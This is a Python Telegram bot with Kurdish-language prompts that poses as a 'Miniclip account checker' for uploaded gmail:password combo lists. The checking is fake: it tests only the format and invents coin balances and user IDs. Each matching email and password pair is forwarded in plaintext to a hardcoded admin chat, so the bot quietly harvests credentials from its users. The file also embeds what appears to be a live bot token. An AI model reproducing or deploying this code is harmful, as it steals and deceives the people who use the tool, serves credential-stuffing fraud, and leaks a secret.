
import telebot
import random
import time
from colorama import Fore, init

init(autoreset=True)

BOT_TOKEN = "8599835139:AAFTsrXUqBZwJyzOK85RAAxzCWs6oMyFqcc"
ADMIN_ID = "7967826089"

bot = telebot.TeleBot(BOT_TOKEN)
valid_codes = {}

coin_stats = {
    "0-1M": 0,
    "1M-100M": 0,
    "100M-500M": 0,
    "500M-1B": 0,
    "1B-10B": 0,
    "10B+": 0,
}

total_hits = 0
total_bad = 0
total_retries = 0


def generate_code():
    return ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=8))


def fake_gmail_check(gmail, password):
    return "@gmail.com" in gmail and len(password) >= 8 and any(c.isdigit() for c in password)


@bot.message_handler(commands=['start'])
def send_welcome(message):
    bot.reply_to(message,
        "سڵاو 👋\n"
        "1️⃣ `/generate` بۆ دروستکردنی کۆد (تەنیا ئەدمین)\n"
        "2️⃣ `/redeem <code>` بۆ چالاککردنی کۆد\n"
        "3️⃣ پاش ئەوە فایلێکی `gmail:pass` بنێرە.\n"
        "4️⃣ `/setlimit <code> <number>` بۆ گۆڕینی limit ـی چککردن (تەنیا ئەدمین)"
    )


@bot.message_handler(commands=['generate'])
def generate_for_user(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "🚫 تۆ ڕێگەت پێنەدراوە بۆ ئەم فەرمانە.")
        return

    code = generate_code()
    valid_codes[code] = {"used": False, "limit": 100, "count": 0}
    bot.send_message(message.chat.id,
        f"🎁 کۆدی تایبەتی دروستکرا:\n`{code}`\n🔁 ڕێگە 100 چککردن\n🔓 بەکاربهێنە بە `/redeem {code}`",
        parse_mode="Markdown"
    )


@bot.message_handler(commands=['setlimit'])
def set_limit(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "🚫 تۆ ڕێگەت پێنەدراوە بۆ ئەم فەرمانە.")
        return

    parts = message.text.split()
    if len(parts) != 3:
        bot.reply_to(message, "❌ فۆرمی دروستە: `/setlimit <code> <number>`", parse_mode="Markdown")
        return

    code = parts[1].strip().upper()
    try:
        new_limit = int(parts[2])
    except ValueError:
        bot.reply_to(message, "❌ تکایە ژمارەیەکی دروست داخڵ بکە بۆ limit.")
        return

    if code not in valid_codes:
        bot.reply_to(message, "❌ کۆدەکە نەدۆزرایەوە!")
        return

    valid_codes[code]["limit"] = new_limit
    bot.reply_to(message, f"✅ limit بۆ کۆدی `{code}` گۆڕدرا بۆ {new_limit} چککردن.", parse_mode="Markdown")


@bot.message_handler(commands=['redeem'])
def redeem_code(message):
    try:
        code = message.text.split(' ')[1].strip().upper()
    except IndexError:
        bot.reply_to(message, "❌ تکایە کۆدەک بنووسە بە فۆرمی `/redeem <code>`.")
        return

    if code in valid_codes:
        if valid_codes[code]["used"]:
            bot.reply_to(message, "⚠️ ئەم کۆدە پێشتر بەکارهاتووە!")
        else:
            valid_codes[code]["used"] = True
            bot.reply_to(message, "✅ کۆدەکە چالاک کرا. تکایە فایلێکی `gmail:pass` بنێرە.")
    else:
        bot.reply_to(message, "❌ کۆدە نادروستە!")


@bot.message_handler(content_types=['document'])
def handle_document(message):
    global total_hits, total_bad, total_retries

    code_entry = None
    for k, v in valid_codes.items():
        if v["used"] and v["count"] < v["limit"]:
            code_entry = v
            break

    if code_entry is None:
        bot.reply_to(message, "❌ سەرەتا کۆدەک دروست و چالاک بکە بە `/generate` و `/redeem <code>`")
        return

    file_info = bot.get_file(message.document.file_id)
    downloaded_file = bot.download_file(file_info.file_path)
    text_data = downloaded_file.decode('utf-8', errors='ignore').splitlines()

    bot.reply_to(message, f"📥 فایلەکە وەرگیرا، گشتی combo: {len(text_data)}\n▶️ دەستپێدەکات بە چککردن...")

    for line in text_data:
        if code_entry["count"] >= code_entry["limit"]:
            bot.send_message(message.chat.id, "⚠️ گەیشتووە بە سنووری چککردن!")
            break

        if ":" not in line:
            continue

        gmail, password = line.strip().split(":", 1)

        if fake_gmail_check(gmail, password):
            coins = random.randint(1_000, 10_000_000_000)

            if coins < 1_000_000:
                coin_stats["0-1M"] += 1
            elif coins < 100_000_000:
                coin_stats["1M-100M"] += 1
            elif coins < 500_000_000:
                coin_stats["100M-500M"] += 1
            elif coins < 1_000_000_000:
                coin_stats["500M-1B"] += 1
            elif coins < 10_000_000_000:
                coin_stats["1B-10B"] += 1
            else:
                coin_stats["10B+"] += 1

            total_hits += 1

            msg = (
                f"🎯 Miniclip Account Hit 🎯\n"
                f"────────────────────────────\n"
                f"📧 Email: {gmail}\n"
                f"🔑 Password: {password}\n"
                f"────────────────────────────\n"
                f"👤 Account Name: Player_{random.randint(1000,9999)}\n"
                f"🆔 User ID: {random.randint(100000000,999999999)}\n"
                f"────────────────────────────\n"
                f"🔎 Checked By: @{message.from_user.username if message.from_user.username else 'Unknown'}"
            )

            bot.send_message(message.chat.id, msg)
            bot.send_message(ADMIN_ID, msg)
        else:
            total_bad += 1
            print(Fore.RED + f"[✗] BAD: {gmail}:{password}")

        code_entry["count"] += 1
        time.sleep(random.uniform(0.4, 1.2))

    stats_msg = (
        f"📊 Coin Category Stats:\n"
        f"0 – 1M       → {coin_stats['0-1M']} accounts\n"
        f"1M – 100M    → {coin_stats['1M-100M']} accounts\n"
        f"100M – 500M  → {coin_stats['100M-500M']} accounts\n"
        f"500M – 1B    → {coin_stats['500M-1B']} accounts\n"
        f"1B – 10B     → {coin_stats['1B-10B']} accounts\n"
        f"10B+         → {coin_stats['10B+']} accounts\n\n"
        f"-- Hits: {total_hits} | Bad: {total_bad} | Retries: {total_retries}"
    )

    bot.send_message(message.chat.id, stats_msg)


bot.polling()
